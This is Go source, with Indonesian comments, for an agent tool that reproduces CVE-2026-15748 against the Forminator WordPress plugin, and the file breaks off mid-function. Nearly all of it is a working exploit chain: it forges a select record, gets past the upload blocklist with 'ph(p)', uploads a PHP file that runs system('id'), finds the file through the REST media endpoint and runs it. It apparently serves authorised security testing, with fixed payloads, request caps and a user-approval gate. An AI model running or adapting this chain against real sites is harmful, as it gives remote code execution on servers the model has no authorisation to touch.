package tools

// forminator_upload — reproduksi CVE-2026-15748 (Forminator Forms
// <= 1.56.1: unauthenticated arbitrary file upload → RCE) pada URL
// milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Payload DIBANGUN tool dan TETAP: file PHP berisi
//     `<?php echo '<canary>';system('id');system('ver');echo '<canary>';?>`
//     — hanya canary acak per-run + perintah recon tetap `id`/`ver`.
//     TIDAK ADA relay perintah arbitrer dari model.
//   - Korpus bypass MIME dan ekstensi TETAP (slice, bukan map): model
//     hanya memilih target (dan — bila perlu — id/nama field form milik
//     user sendiri). TIDAK ADA jalur memilih isi file atau perintah.
//   - Rantai: (1) halaman form diambil untuk form_id/nonce/nama field
//     upload asli + field pembawa; (2) POST multipart ke admin-ajax
//     dengan record select yang dipalsukan (`[return]=1` membuat
//     set_field_data() menyimpannya verbatim, `field_type=upload` membuat
//     process_uploads() memercayainya, `additional-type=ph(p)` lolos
//     blocklist exact-match tapi cocok sebagai regex); (3) file ditulis
//     dengan prefix acak Forminator; (4) path dipulihkan lewat REST media
//     WordPress (`/wp-json/wp/v2/media`) — `use_library=1` mendaftarkan
//     file sebagai attachment, canary di nama file membuatnya bisa
//     ditemukan, dan `source_url` memberi URL persisnya; (5) eksekusi =
//     GET URL itu.
//   - Konfirmasi berlapis: canary per-run di source_url (bukti TULIS) +
//     canary yang sama DAN output `id`/`ver` di badan respons (bukti
//     EKSEKUSI); respons yang membocorkan source (`<?php`) ditolak. RCE
//     diverifikasi dengan canary KEDUA (tulis + cari + eksekusi ulang).
//   - Bila file tertulis tapi PHP tidak dieksekusi (Forminator menulis
//     `.htaccess` SetHandler none di root upload), hasilnya
//     `write_confirmed` — TIDAK pernah dilaporkan sebagai RCE.
//   - Cap request keras per target; preview ≤ 500 karakter.

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// forminatorMaxReqPerTarget: anggaran request per target. Biaya pass
	// penuh yang DIJAMIN muat (TestForminatorCapCoversFullPass menjaga
	// sinkron):
	//
	//	GET halaman form                                 = 1
	//	refresh nonce (bila halaman tidak memuatnya)     = 1
	//	varian 1: POST + REST media + eksekusi           = 3
	//	varian 2 (bila varian 1 tidak tertulis)          = 3
	//	verifikasi canary kedua: POST + REST + eksekusi  = 3
	//	------------------------------------------------------
	//	total                                            = 11
	//
	// Cap 16 menyisakan ruang kepala. Cap membatasi trafik (anti-spam),
	// bukan menjamin enumerasi; urutan tetap (slice) → deterministik.
	forminatorMaxReqPerTarget = 16

	forminatorPreviewLen = 500

	// forminatorBoundary: boundary multipart TETAP.
	forminatorBoundary = "----Agent1337Forminator"

	// forminatorFileBase: batang nama file yang diunggah; canary
	// ditempel di depan supaya attachment bisa dicari lewat REST media.
	forminatorFileBase = "poc"

	// forminatorNonceAction / forminatorSubmitAction: dua aksi AJAX tetap.
	forminatorNonceAction  = "forminator_get_nonce"
	forminatorSubmitAction = "forminator_submit_form_custom-forms"
)

// forminatorBypass satu varian bypass: ekstensi file yang diunggah dan
// key `additional-type` yang dipakai. Key TIDAK boleh literal 'php'
// (blocklist membandingkan exact, case-insensitive), tapi harus cocok
// sebagai regex terhadap ekstensi. Urutan tetap → deterministik.
type forminatorBypass struct {
	ext     string
	mimeKey string
}

var forminatorBypasses = []forminatorBypass{
	{ext: "php", mimeKey: "ph(p)"},     // `ph(p)` regex: cocok `.php`, bukan literal 'php'
	{ext: "phtml", mimeKey: "phtm(l)"}, // cadangan bila handler `.php` dimatikan
}

// forminatorPayload blok PHP tetap: canary + recon id/ver. Tidak ada
// parameter input dari luar — model tidak bisa memilih perintah.
func forminatorPayload(canary string) string {
	return "<?php echo '" + canary + "';system('id');system('ver');echo '" + canary + "';?>\n"
}

// forminatorMedia satu item REST /wp/v2/media.
type forminatorMedia struct {
	ID        int    `json:"id"`
	SourceURL string `json:"source_url"`
}

// forminatorForm data form yang dipanen dari halaman.
type forminatorForm struct {
	formID  string
	nonce   string
	pageID  string
	upload  string // nama field upload ASLI (mis. upload-2)
	carrier string // field pembawa record palsu (mis. select-1)
	fields  map[string]string
}

// forminatorRe* parser HTML. Semua pola sempit; tidak ada eksekusi
// konten target.
var (
	forminatorFormIDRe   = regexp.MustCompile(`(?i)(?:name=["']form_id["']\s+value=["'](\d+)["']|data-form-id=["'](\d+)["'])`)
	forminatorNonceRe    = regexp.MustCompile(`(?i)name=["']forminator_nonce["'][^>]*value=["']([^"']+)["']`)
	forminatorNonceIdRe  = regexp.MustCompile(`(?i)id=["']forminator_nonce["'][^>]*value=["']([^"']+)["']`)
	forminatorPageIDRe   = regexp.MustCompile(`(?i)name=["']page_id["'][^>]*value=["'](\d+)["']`)
	forminatorUploadRe   = regexp.MustCompile(`(?i)<input[^>]*type=["']file["'][^>]*name=["']([^"']+)["']`)
	forminatorUploadRe2  = regexp.MustCompile(`(?i)<input[^>]*name=["'](upload-\d+)["'][^>]*type=["']file["']`)
	forminatorCarrierRe  = regexp.MustCompile(`(?i)name=["'](select-\d+)`)
	forminatorFieldRe    = regexp.MustCompile(`(?i)name=["']([a-z][a-z0-9_-]*-\d+)["']`)
	forminatorInputRe    = regexp.MustCompile(`(?is)<input\b[^>]*>`)
	forminatorTextareaRe = regexp.MustCompile(`(?is)<textarea\b[^>]*name=["']([^"']+)["']`)
	forminatorSelectRe   = regexp.MustCompile(`(?is)<select\b[^>]*name=["']([^"']+)["'][^>]*>(.*?)</select>`)
	forminatorOptionRe   = regexp.MustCompile(`(?is)<option[^>]*value=["']([^"']*)["']`)
	forminatorAttrNameRe = regexp.MustCompile(`(?i)\bname=["']([^"']*)["']`)
	forminatorAttrTypeRe = regexp.MustCompile(`(?i)\btype=["']([^"']*)["']`)
	forminatorAPILinkRe  = regexp.MustCompile(`(?i)<link[^>]+rel=["']https://api\.w\.org/["'][^>]+href=["']([^"']+)["']`)
	forminatorVersionRe  = regexp.MustCompile(`(?i)forminator[^"'\s]*[?&]ver=(\d+)\.(\d+)\.(\d+)`)
)

// forminatorSkipField: nama field yang tidak boleh diisi otomatis.
// Field pembawa (`carrier`) diperiksa terpisah oleh pemanggil: mengirim
// `select-1=<skalar>` di samping `select-1[return]` membuat PHP
// meruntuhkan array menjadi string dan seluruh eksploitasi gagal.
func forminatorSkipField(name string) bool {
	n := strings.ToLower(name)
	switch n {
	case "action", "form_id", "forminator_nonce", "page_id", "current_url",
		"render_id", "form_type", "referer_url", "_wp_http_referer",
		"generator", "viewport", "forminator-multifile-hidden":
		return true
	}
	return strings.HasPrefix(n, "upload-") ||
		strings.HasPrefix(n, "forminator-") ||
		strings.HasPrefix(n, "_wp") ||
		strings.HasPrefix(n, "wp")
}

// forminatorFillValue nilai jinak TETAP per tipe input (deterministik;
// tidak ada konten yang dipilih model).
func forminatorFillValue(typ string) string {
	switch strings.ToLower(typ) {
	case "email":
		return "agent1337@example.com"
	case "tel":
		return "5550100"
	case "url":
		return "https://example.com/"
	case "number":
		return "1"
	case "date":
		return "2026-01-01"
	default:
		return "agent1337"
	}
}

// forminatorParseForm memanen form_id, nonce, page_id, field upload asli,
// field pembawa, dan field lain yang perlu diisi. Deterministik: regex
// berurutan, tidak ada iterasi map.
func forminatorParseForm(html string) forminatorForm {
	f := forminatorForm{fields: map[string]string{}}
	if m := forminatorFormIDRe.FindStringSubmatch(html); m != nil {
		if m[1] != "" {
			f.formID = m[1]
		} else {
			f.formID = m[2]
		}
	}
	if m := forminatorNonceRe.FindStringSubmatch(html); m != nil {
		f.nonce = m[1]
	} else if m := forminatorNonceIdRe.FindStringSubmatch(html); m != nil {
		f.nonce = m[1]
	}
	if m := forminatorPageIDRe.FindStringSubmatch(html); m != nil {
		f.pageID = m[1]
	}
	if m := forminatorUploadRe.FindStringSubmatch(html); m != nil {
		f.upload = m[1]
	} else if m := forminatorUploadRe2.FindStringSubmatch(html); m != nil {
		f.upload = m[1]
	}
	// Field multi-file dirender sebagai `upload-2[]`, sedangkan $_FILES
	// dan element_id memakai nama tanpa `[]`.
	f.upload = strings.TrimSuffix(f.upload, "[]")
	if m := forminatorCarrierRe.FindStringSubmatch(html); m != nil {
		f.carrier = m[1]
	}
	if f.carrier == "" {
		// Cadangan: field non-upload pertama yang punya slug `tipe-N`.
		for _, m := range forminatorFieldRe.FindAllStringSubmatch(html, -1) {
			if strings.HasPrefix(strings.ToLower(m[1]), "upload-") {
				continue
			}
			f.carrier = m[1]
			break
		}
	}

	// Input teks/email/tel/url/number/date → nilai tetap.
	for _, tag := range forminatorInputRe.FindAllString(html, -1) {
		nm := forminatorAttrNameRe.FindStringSubmatch(tag)
		if nm == nil {
			continue
		}
		name := nm[1]
		if name == "" || name == f.carrier || forminatorSkipField(name) {
			continue
		}
		typ := "text"
		if tm := forminatorAttrTypeRe.FindStringSubmatch(tag); tm != nil {
			typ = strings.ToLower(tm[1])
		}
		switch typ {
		case "file", "hidden", "submit", "button", "image", "reset",
			"checkbox", "radio", "password":
			continue
		}
		f.fields[name] = forminatorFillValue(typ)
	}

	for _, m := range forminatorTextareaRe.FindAllStringSubmatch(html, -1) {
		if m[1] != "" && m[1] != f.carrier && !forminatorSkipField(m[1]) {
			f.fields[m[1]] = "agent1337"
		}
	}

	// Select lain → opsi non-kosong pertama. Select pembawa TIDAK diisi:
	// ia harus tetap berupa array.
	for _, m := range forminatorSelectRe.FindAllStringSubmatch(html, -1) {
		name := m[1]
		if name == "" || name == f.carrier || forminatorSkipField(name) {
			continue
		}
		for _, o := range forminatorOptionRe.FindAllStringSubmatch(m[2], -1) {
			if o[1] != "" {
				f.fields[name] = o[1]
				break
			}
		}
	}
	return f
}

// forminatorEndpoints menentukan root REST dan URL admin-ajax. Sumber
// pertama: <link rel="https://api.w.org/"> yang dicetak wp_head (akurat
// untuk instalasi di subdirektori). Cadangan: root host.
func forminatorEndpoints(pageURL, html string) (wpRoot, ajaxURL string) {
	if m := forminatorAPILinkRe.FindStringSubmatch(html); m != nil {
		if u, err := url.Parse(m[1]); err == nil && u.Host != "" {
			p := strings.TrimSuffix(u.Path, "/")
			p = strings.TrimSuffix(p, "/wp-json")
			wpRoot = u.Scheme + "://" + u.Host + p + "/"
			return wpRoot, wpRoot + "wp-admin/admin-ajax.php"
		}
	}
	u, err := url.Parse(pageURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "", ""
	}
	root := u.Scheme + "://" + u.Host + "/"
	return root, root + "wp-admin/admin-ajax.php"
}

// forminatorMediaURL URL pencarian media REST. `?rest_route=` dipakai
// supaya bekerja dengan maupun tanpa pretty permalink.
func forminatorMediaURL(wpRoot, canary string) string {
	q := url.Values{}
	q.Set("rest_route", "/wp/v2/media")
	q.Set("search", canary)
	q.Set("per_page", "10")
	q.Set("orderby", "date")
	q.Set("order", "desc")
	return wpRoot + "?" + q.Encode()
}

// forminatorBuildBody membangun multipart POST. Urutan field TETAP.
// Record pembawa TIDAK PERNAH dikirim sebagai skalar (lihat
// forminatorSkipField).
func forminatorBuildBody(canary string, f forminatorForm, target string, bp forminatorBypass) []byte {
	var b bytes.Buffer
	add := func(name, value string) {
		fmt.Fprintf(&b, "--%s\r\n", forminatorBoundary)
		fmt.Fprintf(&b, "Content-Disposition: form-data; name=%q\r\n\r\n", name)
		b.WriteString(value)
		b.WriteString("\r\n")
	}

	pageID := f.pageID
	if pageID == "" {
		pageID = "0"
	}
	add("action", forminatorSubmitAction)
	add("form_id", f.formID)
	add("forminator_nonce", f.nonce)
	add("page_id", pageID)
	add("current_url", target)
	add("form_type", "cform")
	add("render_id", "0")

	// Record palsu: `return` membuat set_field_data() menyimpannya
	// verbatim tanpa sanitize/validate.
	add(f.carrier+"[return]", "1")
	add(f.carrier+"[name]", f.upload)
	add(f.carrier+"[field_type]", "upload")
	// field_array = konfigurasi yang dipercaya handle_file_upload().
	add(f.carrier+"[field_array][element_id]", f.upload)
	add(f.carrier+"[field_array][file-type]", "single")
	add(f.carrier+"[field_array][upload-method]", "single")
	add(f.carrier+"[field_array][custom-files]", "1")
	add(f.carrier+"[field_array][filetypes][]", "jpg")
	add(f.carrier+"[field_array][additional-type]", bp.mimeKey+"|text/x-php")
	// use_library mendaftarkan file sebagai attachment media → path bisa
	// dipulihkan lewat REST tanpa menebak wp_hash/prefix acak.
	add(f.carrier+"[field_array][use_library]", "1")

	// Field form lain yang perlu diisi (nilai tetap, urutan tetap).
	names := make([]string, 0, len(f.fields))
	for name := range f.fields {
		names = append(names, name)
	}
	sort.Strings(names)
	for _, name := range names {
		add(name, f.fields[name])
	}

	// File part: nama HARUS sama dengan element_id field upload asli
	// supaya satu part memenuhi gate `has_upload` DAN record palsu.
	fmt.Fprintf(&b, "--%s\r\n", forminatorBoundary)
	fmt.Fprintf(&b, "Content-Disposition: form-data; name=%q; filename=%q\r\n", f.upload, canary+"-"+forminatorFileBase+"."+bp.ext)
	b.WriteString("Content-Type: text/x-php\r\n\r\n")
	b.WriteString(forminatorPayload(canary))
	fmt.Fprintf(&b, "\r\n--%s--\r\n", forminatorBoundary)
	return b.Bytes()
}

// forminatorPost mengirim POST multipart dan mengembalikan status + body
// terpotong. Redirect tidak diikuti (klien exploit).
func forminatorPost(ctx context.Context, c *vulnClient, target string, body []byte, used *int, cap int) (int, string, error) {
	if *used >= cap {
		return 0, "", errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, target, bytes.NewReader(body))
	if err != nil {
		return 0, "", err
	}
	req.ContentLength = int64(len(body))
	req.Header.Set("Content-Type", "multipart/form-data; boundary="+forminatorBoundary)
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return resp.StatusCode, string(raw), nil
}

// forminatorFetchNonce POST aksi `forminator_get_nonce` (tanpa auth) untuk
// nonce segar bila halaman memuat nonce kedaluwarsa/cache.
func forminatorFetchNonce(ctx context.Context, c *vulnClient, ajaxURL, formID string, used *int, cap int) (string, error) {
	if *used >= cap {
		return "", errExploitBudget
	}
	*used++
	body := "action=" + url.QueryEscape(forminatorNonceAction) + "&form_id=" + url.QueryEscape(formID)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, ajaxURL, strings.NewReader(body))
	if err != nil {
		return "", err
	}
	req.ContentLength = int64(len(body))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
	var out struct {
		Success bool   `json:"success"`
		Data    string `json:"data"`
	}
	if err := json.Unmarshal(raw, &out); err != nil || !out.Success || out.Data == "" {
		return "", fmt.Errorf("nonce tidak dapat diambil")
	}
	return out.Data, nil
}

// forminatorLocate mencari URL file yang baru ditulis lewat REST media.
// Hanya URL pada host target yang dikembalikan sebagai bisa-di-fetch;
// URL host lain dilaporkan tanpa diambil (tidak pernah mengikuti server
// ke host arbitrer).
func forminatorLocate(ctx context.Context, c *vulnClient, wpRoot, target, canary string, bp forminatorBypass, used *int, cap int) (src string, fetchable bool, err error) {
	status, _, body, err := exploitFetch(ctx, c, forminatorMediaURL(wpRoot, canary), used, cap)
	if err != nil {
		return "", false, err
	}
	if status != http.StatusOK {
		return "", false, fmt.Errorf("REST media status %d", status)
	}
	var items []forminatorMedia
	if err := json.Unmarshal([]byte(body), &items); err != nil {
		return "", false, fmt.Errorf("REST media bukan JSON")
	}
	want := "." + strings.ToLower(bp.ext)
	for _, it := range items {
		s := strings.TrimSpace(it.SourceURL)
		if s == "" || !strings.Contains(s, canary) {
			continue
		}
		if !strings.HasSuffix(strings.ToLower(path.Ext(s)), want) {
			continue
		}
		u, perr := url.Parse(s)
		if perr != nil || u.Host == "" {
			continue
		}
		tu, terr := url.Parse(target)
		if terr != nil || !strings.EqualFold(u.Host, tu.Host) {
			// Bukti tulis ada, tapi URL menunjuk host lain: jangan
			// diambil (batas scope), laporkan apa adanya.
			return s, false, nil
		}
		// Samakan skema dengan target (hindari downgrade/upgrade aneh).
		u.Scheme = tu.Scheme
		return u.String(), true, nil
	}
	return "", false, nil
}

// forminatorHit bukti eksekusi: canary per-run + signature recon.
// Source yang bocor (`<?php`) ditolak — file yang disajikan mentah
// memuat canary tapi tidak pernah memuat output `id`/`ver`.
func forminatorHit(body, canary string) bool {
	if !strings.Contains(body, canary) {
		return false
	}
	if strings.Contains(body, "<?php") {
		return false
	}
	return cmdHasIDOutput(body) || cmdHasVerOutput(body)
}

// forminatorPreview kutipan baris bukti.
func forminatorPreview(body string) string {
	if line, ok := exploitSigLine(body, "uid=", forminatorPreviewLen); ok {
		return line
	}
	if line, ok := exploitSigLine(body, "microsoft windows [version", forminatorPreviewLen); ok {
		return line
	}
	return exploitPrintable(body, forminatorPreviewLen)
}

// forminatorVersion rentang terdampak: <= 1.56.1.
type forminatorVersion struct {
	raw                 string
	major, minor, patch int
}

func forminatorVersionFind(html string) (forminatorVersion, bool) {
	m := forminatorVersionRe.FindStringSubmatch(html)
	if m == nil {
		return forminatorVersion{}, false
	}
	major, _ := strconv.Atoi(m[1])
	minor, _ := strconv.Atoi(m[2])
	patch, _ := strconv.Atoi(m[3])
	return forminatorVersion{raw: m[1] + "." + m[2] + "." + m[3], major: major, minor: minor, patch: patch}, true
}

// forminatorVersionAffected: <= 1.56.1. Versi saja BUKAN bukti — hanya
// gerbang informatif.
func forminatorVersionAffected(v forminatorVersion) bool {
	if v.major != 1 {
		return v.major < 1
	}
	if v.minor != 56 {
		return v.minor < 56
	}
	return v.patch <= 1
}

// ForminatorUpload membuat tool `forminator_upload`.
func ForminatorUpload() *registry.Tool {
	return &registry.Tool{
		Name:        "forminator_upload",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "write_confirmed", "cmd_output"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce CVE-2026-15748 (Forminator Forms <= 1.56.1) on user-approved WordPress pages: a fixed tool-built multipart submission forges a Select record with a `return` key so Forminator stores it unsanitised, marks it as an upload field with a fixed `additional-type` regex that survives the exact-match MIME blocklist, and uploads a fixed canary PHP file that echoes the canary and runs the fixed recon commands id/ver. The uploaded file is located through the public WordPress media REST endpoint (use_library registers it as an attachment; the per-run canary is in the filename), so no path guessing is needed. Confirmation requires the canary in source_url plus canary and command output in the fetched file and is re-verified with a second independent canary; a located file served as source (Forminator's uploads .htaccess active) is reported as write_confirmed, never as RCE. No arbitrary command, file, or path relay; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "WordPress page URL(s) that render a Forminator form with a real upload field, http(s)://host/path (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "form_id", Type: registry.ParamString, Default: "",
				Description: "Optional Forminator form ID when the page does not contain the form markup (parsed from the page by default)"},
			{Name: "nonce", Type: registry.ParamString, Default: "",
				Description: "Optional forminator_nonce; when empty the tool uses the page value or refreshes it through the unauthenticated forminator_get_nonce action"},
			{Name: "field", Type: registry.ParamString, Default: "",
				Description: "Optional name of the genuine file input (e.g. upload-2); parsed from the page by default"},
			{Name: "carrier", Type: registry.ParamString, Default: "",
				Description: "Optional name of the form field used to carry the forged record (e.g. select-1); parsed from the page by default"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runForminatorUpload,
	}
}

// forminatorResult satu baris artifact forminator_upload.jsonl.
type forminatorResult struct {
	Target            string `json:"target"`
	State             string `json:"state,omitempty"` // confirmed | write_confirmed | none
	FormID            string `json:"form_id,omitempty"`
	UploadField       string `json:"upload_field,omitempty"`
	Carrier           string `json:"carrier,omitempty"`
	Bypass            string `json:"bypass,omitempty"`
	ShellURL          string `json:"shell_url,omitempty"`
	ForminatorVersion string `json:"forminator_version,omitempty"`
	Evidence          string `json:"evidence,omitempty"`
	Preview           string `json:"preview,omitempty"`
	Requests          int    `json:"requests"`
	Note              string `json:"note,omitempty"`
}

type forminatorOutcome struct {
	result   forminatorResult
	rows     []registry.Row
	counters map[string]int64
}

func runForminatorUpload(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	override := forminatorForm{
		formID:  strParam(in.Params, "form_id", ""),
		nonce:   strParam(in.Params, "nonce", ""),
		upload:  strParam(in.Params, "field", ""),
		carrier: strParam(in.Params, "carrier", ""),
		fields:  map[string]string{},
	}

	counters := map[string]int64{}
	var results []forminatorResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := forminatorOne(ctx, client, target, override)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		switch oc.result.State {
		case "confirmed":
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("confirmed CVE-2026-15748 RCE @ %s (form=%s field=%s) — %s",
					oc.result.Target, oc.result.FormID, oc.result.UploadField, oc.result.Preview))
			}
		case "write_confirmed":
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("write_confirmed CVE-2026-15748 upload @ %s — file tertulis di %s tapi PHP tidak dieksekusi",
					oc.result.Target, oc.result.ShellURL))
			}
		}
		if oc.result.ForminatorVersion != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("Forminator %s terdeteksi @ %s (fingerprint; versi saja bukan bukti)",
				oc.result.ForminatorVersion, oc.result.Target))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada upload CVE-2026-15748 yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: file PHP dibangun tool (canary + perintah recon tetap id/ver) dan korpus bypass MIME/ekstensi TETAP — tidak ada jalur memilih perintah, isi file, atau path arbitrer dari model",
		fmt.Sprintf("cap keras %d request/target, %d target — varian kedua dan verifikasi hanya dipakai bila perlu", forminatorMaxReqPerTarget, exploitMaxTargets),
		"rantai: record select palsu ([return]=1, field_type=upload, additional-type=ph(p)) → file .php tertulis dengan prefix acak → path dipulihkan lewat REST media (use_library=1, canary di nama file) → eksekusi via GET; konfirmasi = canary + output id/ver, diverifikasi canary KEDUA",
		"respons yang membocorkan source (`<?php`) atau file yang hanya bisa diunduh tanpa eksekusi dilaporkan sebagai write_confirmed — TIDAK pernah sebagai RCE",
		"Forminator menulis .htaccess SetHandler none di root upload; bila aktif, file tertulis tapi inert (laporan jujur, bukan klaim RCE)",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		p := filepath.Join(in.Workdir, "forminator_upload.jsonl")
		if err := writeJSONL(p, results); err != nil {
			ev.Log("warn", "gagal menulis forminator_upload.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "forminator_upload.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "forminator_upload", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// forminatorAttempt hasil satu percobaan tulis+cari: bypass yang dipakai,
// canary, URL file, dan apakah URL itu boleh diambil.
type forminatorAttempt struct {
	bypass    forminatorBypass
	canary    string
	shellURL  string
	fetchable bool
}

// forminatorWriteOnce mengirim satu varian tulis lalu mencari hasilnya di
// media library. false = tidak ada file teramati untuk varian ini.
//
// nonceRefreshed dipakai bersama antar-varian: nonce dari halaman bisa
// kedaluwarsa/cache, dan Forminator menjawab HTTP 200 + "Invalid nonce".
// Sekali refresh (aksi forminator_get_nonce, tanpa auth) lalu ulangi.
func forminatorWriteOnce(ctx context.Context, c *vulnClient, f *forminatorForm, target, wpRoot, ajaxURL string, bp forminatorBypass, nonceRefreshed *bool, used *int) (forminatorAttempt, bool) {
	if ctx.Err() != nil {
		return forminatorAttempt{}, false
	}
	canary := exploitCanary()
	body := forminatorBuildBody(canary, *f, target, bp)
	status, resp, perr := forminatorPost(ctx, c, ajaxURL, body, used, forminatorMaxReqPerTarget)
	if perr != nil {
		// Forminator menjawab error di jalur colliding-name — itu signature
		// yang diharapkan, jadi hanya kegagalan jaringan/anggaran yang
		// menggugurkan.
		return forminatorAttempt{}, false
	}
	// 5xx berarti server gagal sebelum menulis; 2xx/4xx (JSON error dari
	// Forminator) tetap dicari karena file bisa sudah tertulis.
	if status >= 500 {
		return forminatorAttempt{}, false
	}
	if !*nonceRefreshed && strings.Contains(resp, "Invalid nonce") {
		*nonceRefreshed = true
		fresh, nerr := forminatorFetchNonce(ctx, c, ajaxURL, f.formID, used, forminatorMaxReqPerTarget)
		if nerr != nil {
			return forminatorAttempt{}, false
		}
		f.nonce = fresh
		body = forminatorBuildBody(canary, *f, target, bp)
		if status, _, perr = forminatorPost(ctx, c, ajaxURL, body, used, forminatorMaxReqPerTarget); perr != nil || status >= 500 {
			return forminatorAttempt{}, false
		}
	}
	src, okFetch, lerr := forminatorLocate(ctx, c, wpRoot, target, canary, bp, used, forminatorMaxReqPerTarget)
	if lerr != nil || src == "" {
		return forminatorAttempt{}, false
	}
	return forminatorAttempt{bypass: bp, canary: canary, shellURL: src, fetchable: okFetch}, true
}

// forminatorExec mengambil URL file dan memeriksa bukti eksekusi. Body
// dikembalikan hanya bila hit.
func forminatorExec(ctx context.Context, c *vulnClient, u, canary string, used *int) (string, int, bool) {
	st, _, body, err := exploitFetch(ctx, c, u, used, forminatorMaxReqPerTarget)
	if err != nil {
		return "", 0, false
	}
	if forminatorHit(body, canary) {
		return body, st, true
	}
	return body, st, false
}

// forminatorOne memproses satu target: panen form → tulis (varian tetap)
// → pulihkan path via REST → eksekusi → verifikasi canary kedua.
// Deterministik: urutan varian tetap; canary acak hanya mengisi payload.
func forminatorOne(ctx context.Context, c *vulnClient, target string, override forminatorForm) forminatorOutcome {
	oc := forminatorOutcome{counters: map[string]int64{}}
	oc.result = forminatorResult{Target: target}
	used := 0
	finish := func() forminatorOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) forminatorOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	// ---- Panen form ---------------------------------------------------
	_, _, page, err := exploitFetch(ctx, c, target, &used, forminatorMaxReqPerTarget)
	if err != nil {
		return fail("halaman form tidak dapat diambil (target mati/timeout?)")
	}
	f := forminatorParseForm(page)
	if override.formID != "" {
		f.formID = override.formID
	}
	if override.nonce != "" {
		f.nonce = override.nonce
	}
	if override.upload != "" {
		f.upload = override.upload
	}
	if override.carrier != "" {
		f.carrier = override.carrier
	}
	if v, ok := forminatorVersionFind(page); ok {
		oc.result.ForminatorVersion = v.raw
		if forminatorVersionAffected(v) {
			oc.counters["fingerprint"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "fingerprint",
				Detail: sanitizeDetail(fmt.Sprintf("Forminator %s berada di rentang terdampak (versi saja bukan bukti)", v.raw)),
				Extra:  extraJSON(map[string]any{"forminator_version": v.raw}),
			})
		} else {
			note(fmt.Sprintf("Forminator %s di luar rentang advisory — rantai tetap dicoba (versi dari aset bisa tidak akurat)", v.raw))
		}
	}
	if f.formID == "" || f.upload == "" || f.carrier == "" {
		return fail("form Forminator dengan field upload + field pembawa tidak ditemukan di halaman (pakai form_id/field/carrier bila form dimuat via AJAX)")
	}
	oc.result.FormID = f.formID
	oc.result.UploadField = f.upload
	oc.result.Carrier = f.carrier

	wpRoot, ajaxURL := forminatorEndpoints(target, page)
	if wpRoot == "" || ajaxURL == "" {
		return fail("URL target tidak valid (butuh http(s)://host)")
	}
	if f.nonce == "" {
		fresh, nerr := forminatorFetchNonce(ctx, c, ajaxURL, f.formID, &used, forminatorMaxReqPerTarget)
		if nerr != nil {
			return fail("nonce form tidak ditemukan di halaman dan refresh forminator_get_nonce gagal")
		}
		f.nonce = fresh
	}

	// ---- Tulis + pulihkan path, per varian ----------------------------
	var att forminatorAttempt
	written := false
	nonceRefreshed := false
	for _, bp := range forminatorBypasses {
		if ctx.Err() != nil {
			return fail("dibatalkan")
		}
		var ok bool
		att, ok = forminatorWriteOnce(ctx, c, &f, target, wpRoot, ajaxURL, bp, &nonceRefreshed, &used)
		if ok {
			written = true
			break
		}
	}
	if !written {
		oc.counters["unlocated"]++
		oc.result.State = "none"
		if used >= forminatorMaxReqPerTarget {
